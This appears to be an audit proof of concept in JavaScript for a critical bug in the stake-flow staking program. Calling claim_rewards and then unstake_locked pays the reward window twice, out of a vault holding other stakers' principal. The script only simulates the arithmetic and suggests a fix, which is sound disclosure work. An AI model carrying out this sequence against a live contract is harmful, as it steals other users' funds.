// PoC #3 — stake-flow: unstake_locked double-pays rewards (Critical)
// Target: stake-flow/programs/stake-flow/src/lib.rs
//   - claim_rewards   (lines 442-517): pending = total_rewards - reward_debt ; then reward_debt = total_rewards
//   - unstake_locked  (lines 355-439): pays amount + rewards, computed over the FULL window,
//                                      and NEVER subtracts reward_debt.
// Rewards are paid out of stake_vault, which holds every staker's PRINCIPAL -> this drains other users.

const SECONDS_PER_YEAR = 365n * 24n * 60n * 60n;
const BPS = 10_000n;

// reward over a window, exactly as both handlers compute it (u128 mul-before-div).
function reward(amount, rateBps, duration) {
  return (amount * rateBps * duration) / (SECONDS_PER_YEAR * BPS);
}

const amount = 100n * 1_000_000_000n; // 100 tokens locked
const rateBps = 1_000n;               // 10%
const oneYear = SECONDS_PER_YEAR;     // staked for exactly 1 year (lockup expired)

const fullWindowReward = reward(amount, rateBps, oneYear); // = 10 tokens

// --- Honest path: just unstake_locked ---
let honest_principal = amount;
let honest_rewards = fullWindowReward;
const honestTotal = honest_principal + honest_rewards;

// --- Exploit path: claim_rewards (right before unstake), THEN unstake_locked ---
// claim_rewards: pending = total_rewards - reward_debt(0) = fullWindowReward ; sets reward_debt = fullWindowReward
const claimed = fullWindowReward - 0n;
// unstake_locked: pays amount + reward(full window) AGAIN, ignoring reward_debt
const unstakePaid = amount + fullWindowReward;
const exploitTotal = claimed + unstakePaid;

const f = (x) => (Number(x) / 1e9).toString();

console.log("Locked stake: 100 tokens, 10% rate, 1 year (lockup expired).\n");
console.log(`Reward owed for the window:            ${f(fullWindowReward)} tokens`);
console.log("");
console.log(`Honest (unstake only):                principal ${f(honest_principal)} + rewards ${f(honest_rewards)} = ${f(honestTotal)} tokens`);
console.log(`Exploit (claim_rewards, then unstake):`);
console.log(`   claim_rewards pays:                 ${f(claimed)} tokens   (reward_debt set to ${f(fullWindowReward)})`);
console.log(`   unstake_locked pays (ignores debt): ${f(unstakePaid)} tokens`);
console.log(`   ------------------------------------`);
console.log(`   attacker receives:                  ${f(exploitTotal)} tokens`);
console.log("");
const stolen = exploitTotal - honestTotal;
console.log(`Over-payment vs. what is owed:         ${f(stolen)} tokens  (the reward window is paid TWICE)`);
console.log("");
console.log("Because rewards come out of stake_vault (shared principal pool), that extra");
console.log(`${f(stolen)} tokens is drained directly from OTHER stakers' principal. CRITICAL.`);
console.log("Fix: in unstake_locked, rewards = total_accrued - user_stake.reward_debt (as claim_rewards does).");
